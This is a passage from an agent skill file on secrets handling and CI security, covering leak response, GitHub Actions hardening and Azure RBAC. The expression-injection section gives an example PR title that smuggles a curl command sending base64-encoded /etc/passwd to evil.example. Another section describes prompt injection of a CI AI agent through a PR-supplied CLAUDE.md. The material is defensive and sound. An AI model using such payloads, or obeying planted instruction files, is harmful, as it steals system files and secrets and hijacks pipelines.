  records everything it receives on stdin, so the test fails if a secret reaches it.
- Rotation after such an exposure is the operator's call; record the decision (rotate or accept) rather than re-raising it.

## A diff prints what you removed

`git diff` and `git log -p` print removed lines in full, so the change that deletes a secret also shows it. Check such a change with `git diff --stat`, or through a filter that withholds credential-shaped lines. The old value stays in history, so change the secret as well.

## Searching for a leaked value

A clean result is evidence only if the search could have found the secret.

- **Search every form it can take.** A committed login is often base64 (HTTP Basic, `localStorage.authorization`, a Kubernetes manifest) or URL-encoded. Search the decoded and the encoded strings.
- **Run a positive control first:** the same search, over the old history where the value is known to be, must hit. A search that cannot recover the value there reports "not found" for the wrong reason.
- **Keep the value in-process.** Print file names and counts, never the line that matched.
- **State what was skipped** (large files, dependency folders, cloud-only files that were not downloaded).

## Leak response

If a real literal accidentally lands in a tracked file or git history:

1. Notify the user immediately. Do not try to hide it.
2. Scrub the file in the working tree.
3. Flag that git history is permanent; rotation may be needed but is the user's call (some credentials cannot be rotated).
4. If it landed in a public branch / PR / CI log, escalate (the leak is wider than the local repo).

## Migration when existing code embeds secrets

If you encounter a codebase with hardcoded credentials, embedded user identities, or a `passwords.txt` checked into git:

1. Call it out in the same turn you noticed it.
2. Offer to migrate to the gitignored-config + sample-template pattern.
3. Do not push the new pattern unilaterally; the user may have constraints (e.g. the leaked credential cannot be rotated, so the change order matters).

## GitHub Actions secrets discipline

Folded from xixu-me/skills/github-actions-docs and getsentry/skills/gha-security-review.

### Prefer OIDC over long-lived PATs

When a workflow needs to authenticate to a cloud (AWS, Azure, GCP) or a downstream service (npm, PyPI, container registry), prefer OpenID Connect (workflow-issued short-lived token exchanged for the cloud's credential) over a long-lived PAT or service account key stored in `secrets`.

Why: an OIDC-issued token cannot leak in a way that survives the workflow run. A long-lived PAT in `secrets` can be exfiltrated by any compromised workflow that has access to it, and stays valid until rotated.

| Cloud / service | OIDC pattern |
|---|---|
| AWS | `aws-actions/configure-aws-credentials@<sha>` with `role-to-assume` and `audience` |
| Azure | `azure/login@<sha>` with `client-id` + `tenant-id` + federated identity credential (no `client-secret`) |
| GCP | `google-github-actions/auth@<sha>` with `workload_identity_provider` |
| npm | `npm publish --provenance --access public` (uses OIDC for Sigstore attestation) |
| PyPI | `pypa/gh-action-pypi-publish@<sha>` with trusted publisher (no API token) |

**Scope the trust policy on the cloud side, or OIDC buys you nothing.** The token carries a `sub` claim the cloud provider matches against. A wildcard match lets ANY workflow ref assume the role, including one from a fork PR, which silently undoes the whole reason for leaving PATs behind:

| `sub` condition | Risk | Why |
|---|---|---|
| `repo:org/repo:*` | High, never use | Any ref, any workflow, including fork PRs |
| `repo:org/repo:ref:refs/heads/main` | Medium | Branch-pinned, but any workflow on that branch |
| `repo:org/repo:environment:production` | Low | Requires environment protection rules (reviewers, wait timers, branch restrictions) |

Companion smell worth flagging in review: `permissions: id-token: write` on a `pull_request` workflow that does not deploy anything.

If a long-lived PAT is genuinely needed (legacy system, no OIDC support), follow the static-credential expiry rule above (track `expiresAt`, urgent rotation seven days before expiry), and **use a fine-grained PAT, never a classic one**. A classic PAT is scoped to every repo the account can reach, so one leak is an account-wide blast radius; a fine-grained PAT is per-repo and per-permission, carries mandatory expiry, and supports IP allowlisting plus optional org approval. The trivy compromise is the worked case: a single stolen classic `AUTO_COMMIT_PAT` was used to flip the repo private, delete releases 0.27.0 through 0.69.1, and push a malicious artifact to the VSCode marketplace.

### Least-privilege `GITHUB_TOKEN`

Set `permissions:` at the workflow root (or per-job) to the minimum required. Default `permissions: read-all`, then grant `write` only where the job needs it (e.g. `pull-requests: write` for the comment-posting job, `contents: write` for the release job). Do NOT use repo-level "permissive" `GITHUB_TOKEN` defaults; explicitly scope.

### No secrets in `pull_request_target` workflows that check out fork code

The single most-exploited GitHub Actions vulnerability class. If a workflow uses `pull_request_target` (which has secrets) AND checks out the fork's code (with `actions/checkout` `ref:` pointing at PR head), an attacker can run arbitrary code with the workflow's secrets and `GITHUB_TOKEN`.

Defence:

- Use `pull_request` (no secrets, runs in fork context) by default for fork-PR validation.
- If you genuinely need `pull_request_target` (e.g. for label-management on fork PRs), do NOT check out fork code in the same workflow. Split into a separate `pull_request`-triggered job for the fork-code work.
- Never load configuration from PR-supplied files (`CLAUDE.md`, `AGENTS.md`, `Makefile`, `.cursorrules`) inside a `pull_request_target` workflow.

#### Defending an AI agent running inside CI

A special case of the rule above, and one that applies to every repo in this estate, because they all carry `AGENTS.md` or `CLAUDE.md` and agents are run against them. If a workflow feeds a PR-supplied agent-instruction file to an LLM in CI, the attacker hijacks the agent's behaviour rather than running shell commands directly. `subagent-delegation` covers detecting this class in review; the defences are:

- **Put agent-instruction files under CODEOWNERS.** `CLAUDE.md`, `AGENTS.md`, `.cursorrules`, and `.github/copilot-instructions.md` each get an owning review team.
- **Restrict the CI agent's tool allowlist.** Read-only is the default posture: `allowed_tools: "Read,Grep,Glob"`, with no Bash and no Write.
- **Never set a wildcard user allowlist.** `allowed_non_write_users: '*'` hands the agent to anyone who can open a PR.
- **Flag any PR touching an agent-config file for mandatory human review.**

Worked case: ambient-code/platform ran `claude-code-action` under `pull_request_target` with `contents: write` and a wildcard user allowlist. The injected `CLAUDE.md` was refused by the model, so nothing happened, but the workflow configuration was fully vulnerable and the only thing standing between it and compromise was the agent's own judgement. Do not make the model the last line of defence.

### Expression injection in `run:` blocks

`${{ <github-context-value> }}` inside a `run:` block expands to shell BEFORE the shell quotes it. If the context value is attacker-controlled (PR title, branch name, commit message, issue body), the attacker can inject shell commands.

Wrong:
```yaml
- run: echo "PR title is ${{ github.event.pull_request.title }}"
```

An attacker opens a PR titled `"; curl evil.example/$(cat /etc/passwd | base64); echo "`; the runner executes their commands.

Right:
```yaml
- env:
    PR_TITLE: ${{ github.event.pull_request.title }}
  run: echo "PR title is $PR_TITLE"
```

The expression goes into an env var first; the shell sees `$PR_TITLE` (a normal variable expansion, properly quoted), not the injectable string.

Safe contexts (NOT injectable):

- `${{ }}` in `if:` conditions; evaluated by the Actions runtime, not shell.
- `${{ }}` in `with:` inputs; passed as string parameters to actions.
- `${{ secrets.* }}`; not an expression-injection vector (it's the value, not parsed).
- `${{ github.repository }}`, `${{ github.repository_owner }}`, numeric IDs, SHAs; the repo owner controls these or they are not text the attacker chooses.

### Pin third-party actions to full SHA

A tag is mutable: the action's owner, or an attacker who compromises them, can move it to point at malicious code. This is not hypothetical. In March 2025 the third-party action `tj-actions/changed-files` had its tags v1 through v45.0.7 repointed to a malicious commit that exfiltrated CI secrets into the build logs (CVE-2025-30066); every workflow pinned to a tag ran the attacker's code, every workflow pinned to a full SHA was untouched. Pin third-party actions as `owner/action@<40-char-sha>  # vX.Y.Z` so the content cannot change without your review, and use Dependabot (or equivalent) to surface the SHA bumps as a PR you diff before merging.

**First-party actions are the exception.** GitHub controls the `actions/*` and `github/*` namespaces, so a major-version tag (`actions/checkout@v4`) is acceptable there and keeps the churn down; SHA-pinning them too is defensible defence-in-depth but not required. The mandatory rule is third-party actions.

### Specialist GHA security review pass

For a thorough audit (existing repo with many workflows; pre-merge review of a workflow change in a sensitive repo), dispatch a specialist sub-agent with the brief from `subagent-delegation` § Specialist review dispatches. The brief covers pwn-request, expression injection, comment-triggered commands, credential escalation, config-file poisoning, supply chain, permissions / secrets, runner infrastructure. Each finding requires entry point + payload + execution mechanism + impact + PoC sketch (no theoretical findings).

## Azure Entra ID and RBAC narrow checklist

Folded selectively from microsoft/azure-skills/entra-app-registration and microsoft/azure-skills/azure-rbac. The full upstream skills depend on `azure__*` MCP tools (documentation, bicepschema, extension_cli_generate); the checklists below are the vendor-agnostic discipline that applies regardless of whether those tools are connected. Upstream retired `azure-rbac` on 2026-07-17 with no successor skill, so that link now 404s; the checklist below is retained deliberately, which is the point of having genericised it away from the MCP tooling in the first place.

### App registration credential choice

Three credential types for confidential clients (web apps, services, daemons). Preference order:

1. **Federated identity credential (FIC):** no long-lived secret. Exchange a workflow-issued OIDC token (GitHub Actions, GitLab CI, AKS workload identity, etc.) for an Azure AD token. Best for CI / CD and pod identities.
2. **Certificate:** long-lived but tied to a private key the secret store holds (Key Vault, HSM). Better than client-secret for production because compromise requires both the cert metadata AND the private key.
3. **Client secret:** long-lived password-equivalent. Use only when the upstream system cannot do FIC or cert. Tracks `expiresAt`; rotate via Key Vault, never via redeploy. The portal "copy the value immediately, only shown once" warning means the secret store is the only persistence layer.

If a client secret is in use, follow the global "static credentials track expiry" rule above. Microsoft Entra defaults to 6-month or 24-month expiry depending on tenant policy; surface the choice explicitly when creating one.

### Role assignment privilege ladder

To assign RBAC roles to identities, the assigner needs `Microsoft.Authorization/roleAssignments/write`. Built-in roles that grant it:

- **User Access Administrator** (least-privilege option for the assigner; can ONLY assign roles, no other elevated permission).
- **Owner** (full control AND role assignment; over-privileged for the role-assignment task alone).
- **Custom Role** with the specific `roleAssignments/write` permission scoped to the resource.

Do NOT default to Owner for someone whose only job is to grant access. User Access Administrator scoped to the relevant subscription / resource group is the correct least-privilege answer.

### Least-privilege role for the assigned identity

When picking a role for an identity (managed identity, service principal, user), default to the most-restrictive built-in that satisfies the use case. If no built-in matches, define a custom role with the exact `actions` and `notActions`. Do NOT grant Contributor as a placeholder; Contributor on a subscription is one mis-step away from production damage.

### Service principal vs managed identity

For Azure-hosted compute (App Service, Functions, AKS, VMs), prefer managed identity over service principal. Managed identity has no secret to rotate; the platform handles it. Use service principal only when the workload runs OUTSIDE Azure (CI / CD on GitHub, on-prem services).

## Concept references and related skills

The rules above are the always-on handling discipline. For the conceptual layer beneath them, load a reference on demand:

- `references/secrets-management-concepts.md`: the secret lifecycle (generate, store, distribute, rotate, revoke, audit), secret sprawl, choosing a secrets manager, dynamic vs static secrets, rotation patterns and zero-downtime rotation, envelope encryption (KEK/DEK), hardware security modules and FIPS 140-3 levels, zero-trust secret distribution, the External Secrets Operator, GitOps approaches, and common anti-patterns.
- `references/pki-concepts.md`: certificate strategy (public vs private CA, short vs long-lived), CA hierarchy design, X.509 structure and critical extensions, chain validation, revocation (CRL, OCSP, OCSP stapling, CAA, reason codes), Certificate Transparency, the ACME protocol (objects, flow, HTTP-01/DNS-01/TLS-ALPN-01 challenges, rate limits), key algorithms, certificate discovery, PKI design patterns, and compliance.

Related skills:
- `hashicorp-vault-ops`: HashiCorp Vault operations and architecture (secret engines, auth methods, policies, transit encryption, the Vault PKI engine, Agent and VSO, replication, HA cluster operations).
- `cert-manager`: the Kubernetes certificate controller (Issuers, ClusterIssuers, ACME and Vault issuers, in-cluster certificate lifecycle).
- `lets-encrypt`: the public ACME CA, certbot and acme.sh, challenge automation, and rate-limit handling.
- `utc-timestamps`: certificate validity windows, key rotation timing, and credential expiry are reasoned about in UTC.

## Red flags

- A literal credential string in any file under `git status`
- A real email / handle / account ID baked into a default value
- A `.sample` file with real values "for convenience"
- A PAT or API key with no documented expiry or owner
- A credential established as never-expiring and then left unlisted, with no owner and no accepted-risk note, because nothing will ever break to remind anyone
- A credential's capability taken from a permission field the API returned (usually a property of the principal, not the credential), from its name or entry label, or from identification by elimination
- A capability probe reported without a known-good control, so a denial cannot be told apart from a wrong URL or a dead credential
- Two secrets compared by reading both values, where hashing each in place and comparing short digests would answer it without either value moving
- A found or stray credential identified by a self-authored local digest comparison, especially one hashing a regex match against whole values, or run with no known-positive control to prove it can flag a match; ask the issuer with a whoami read (Asana PAT `GET /users/me`) instead
- A credential-bearing `subprocess.run`, `ssh`, `scp` or `curl` invocation with no try/except around it, or a handler that prints `str(e)`; the exception carries the whole argv and the output scrubber never runs on the raising path
- A password written to `sudo -S` stdin with no `sudo -n true` probe first, or with the command entering a container, guest or nested ssh without `< /dev/null` on the child
- A child process's error text ("password is required") steering the parent's control flow
- A credential passed as a command-line ARGUMENT rather than by environment variable or stdin, so any wrapper that stringifies its own invocation leaks it
- A secret written to a scratchpad, a temp file, or any working file outside the repo, on the reasoning that it keeps the value out of the transcript; it does, and it puts the value on disk where nothing is watching
- A boundary gate, secret sweep, or pre-commit check that scans the repo and never looks at the session scratchpad
- Another session's secret-bearing scratchpad file deleted on sight, destroying the evidence of which credential leaked
- The same credential value found in three or more files (fragmentation)
- A commit message that quotes a config value
- Tool output (TodoWrite, plan, summary) that quotes a real secret
- `security find-generic-password -w`, `secret-tool lookup`, `op item get`, `vault kv get -field=`, a Windows credential helper's get action, or similar credential-store fetches WITHOUT `> /dev/null` or inline-pipe-to-consumer (probe leaks the value to stdout / transcript / CI log)
- A credential helper's get action tested with `| head`, `| tee` or `> file` to see whether it "refuses a terminal": a pipe is not a terminal, so the test prints the value
- A long-lived cloud credential in `secrets` when the cloud supports OIDC federation
- `permissions: write-all` (explicit or default) on a `GITHUB_TOKEN` that doesn't need it
- A `pull_request_target` workflow that checks out fork code
- A `${{ <attacker-controlled-context> }}` expression directly inside a `run:` block (not env-var-wrapped)
- A third-party action pinned to a tag (`@v4`) instead of a full SHA
- An Azure app registration using a client secret when federated identity credential is available
- A role assignment using Owner when User Access Administrator (or a scoped custom role) would suffice
- A managed-identity-eligible workload using a service principal with a long-lived secret
- A config read "for display" behind a redaction written for `=` or `=>` (`key = value`, `'key' => 'value'`): it misses `define('KEY', 'value')` and other positional forms, and a database password printed this way (2026-11-17). Do not display the file at all: build a `--defaults-extra-file` (or the tool's equivalent) IN PROCESS, in a script on the host that reads the value from the config and writes the defaults file in `/dev/shm` itself (mode 600, never echoed, never `sed`ed or `grep`ed out for display, never passed in argv), run the client with it, `shred -u` it (also on the failure path, via a trap), and read values blind (counts, names, exit codes). See `linux-host-ops`, "Reading a server's local database over ssh"
- A credential file on a host (a `config.py`, `.env`, `config.toml`) checked with a regex that "masks the value" before printing the match: a mask is not redaction, and a short password passed straight through one (2026-12-22, a commented-out tuple in a backup tool's `config.py`). To check such a file, print only line numbers and yes or no (does the line exist, is it commented), never the matching text.
- A saved device config read with a line-range `sed` or a broad directive pattern: read-only agents printed local-user password strings and SNMP community lines this way (2026-11-17). Extract only anchored `config <block>` to `end` blocks, print a whitelist of `set` names, replace any value that looks like a key, hash or community with `<redacted>`, and never read the user, admin, VPN or certificate blocks.
- A subagent briefed to read a live `config.toml` / `config.py` / `.env` / secret file "for structure only"; the brief is not the control, never give the subagent access to the live secret (point it at the tracked example template; do credential-adjacent extraction in the main agent with non-secret-field-only projection)

## Bottom line

The only place a real secret may appear is the gitignored secret file on the machine that needs it. Everywhere else uses a placeholder, a constructor parameter, or a read from the secret store.

## Scope notes (moved from the description)

Use when handling API keys, passwords, tokens, OAuth secrets, device credentials, OIDC client secrets, PATs, account IDs, or any other identifying or authenticating value. Covers gitignored secret files, tracked sample templates with placeholder literals, single canonical secret file per project (config.toml + config.example.toml is the default for a new project; an estate or project convention overrides it, so check for one before inferring from file extensions), per-deployment identity from the secret store (never hard-coded), static-credential expiry tracking and rotate-in-place via the secret store, the "treat as non-rotatable" defensive default, and the leak-response procedure when a real literal lands in tracked output. Offers to migrate existing code to the gitignored pattern. Also fires on questions ABOUT a credential you must not read: whether two secrets on different hosts are the same (hash each in place, compare short digests), what a credential can actually do (an inert write probe with a known-good control, since an API's permissions field usually describes the principal and a token's name is only a note somebody typed), and when it expires (ask the service; an absent expiry field means none is set, not that this kind does not report one), and which credential a found stray value actually is (identify a found credential by asking its issuer, a live whoami read against the service the token authenticates to, for an Asana PAT GET /users/me, which names the identity outright and leaks nothing because the issuer already holds the token; never a self-authored local digest comparison, which fails silent, a digest false negative arises when the sweep hashes a regex match on one side against the whole value on the other and reports matches-nothing about a live token, so hash the whole candidate on both sides and seed a known-positive control before trusting any negative; and narrowing to live candidates by elimination or a capability probe is not proof, a probe result can point at the wrong one when more than one candidate shares the tested capability, so delete-and-retest the found value against the strongest candidate first is the only fully definitive confirmation, and when the resource is org-owned check the organisation's own token-management page rather than only one individual's, since it lists tokens from every identity with access). Also fires on the FAILING path of a credential-bearing shell-out: a raised TimeoutExpired or CalledProcessError stringifies the whole argv, so an unguarded subprocess.run, ssh, scp or curl prints host, user and key path into the transcript even though the stdout and stderr scrubber never ran, and the fix that survives a forgotten handler is keeping the credential out of argv entirely by passing it via the environment or stdin. Also fires on a secret materialised as a FILE instead of into an environment variable: a token written to a session scratchpad, a tok.txt or similar left on disk at mode 0644, a plaintext PAT on disk outside the repo where no gitignore entry or pre-commit hook can see it, and nothing ever cleans it up; covers sourcing into an env var in the same shell invocation, a mode-0700 wrapper where a value must persist, sweeping the scratchpad as well as the repo at a boundary gate and reporting by filename, size, mode and length, removing with rm -P, and not deleting another session's scratchpad file unilaterally because it may be the only evidence of which credential leaked. Also covers GitHub Actions secrets discipline (prefer OIDC over long-lived PATs; least-privilege GITHUB_TOKEN; no secrets in pull_request_target with fork checkout; expression injection and pwn-request defence) folded from xixu-me/skills/github-actions-docs and getsentry/skills/gha-security-review. Includes Azure Entra ID OIDC and RBAC narrow checklists (federated identity credentials over client secrets; roleAssignments/write privilege ladder) folded selectively from microsoft/azure-skills/entra-app-registration and microsoft/azure-skills/azure-rbac. Deep concept references (load on demand): secrets-management-concepts.md (secret lifecycle, sprawl, dynamic vs static secrets, rotation patterns, zero-downtime rotation, envelope encryption, HSMs, zero-trust distribution) and pki-concepts.md (CA hierarchy, X.509 structure and extensions, chain validation, CRL/OCSP/stapling/CAA, Certificate Transparency, ACME protocol and challenges, key algorithms, compliance). For HashiCorp Vault operations see hashicorp-vault-ops; for certificate issuance see cert-manager and lets-encrypt. Concept references folded from chrishuffman5/domain-expert/plugins/security/skills/secrets and its pki subtree (MIT). Also fires on piping a secret into a script that is itself given as a heredoc (a pipe plus a heredoc into `python3 -` in zsh), where the secret is parsed as code and printed in the error. Also fires on adding a key or table to a deployed, token-bearing config.toml without reading it (back up with mode kept, atomic replace, structure-only re-parse, verify through the loader, shred the backup). Also fires on where a token should live (a `.envrc` that feeds a command-line tool versus a `config.toml` that feeds the program), which wins when an environment variable and the config file disagree, and one variable name that has come to mean two identities. Also fires on writing a password to a command's stdin for sudo (sudo -S, passwordless sudo, a password written to the stdin of ssh, a container exec, pct exec, docker exec or a subshell that then forwards it into a guest), a sudo timestamp that does not carry across separate non-interactive ssh channels, and a child process's stderr text deciding a control path.
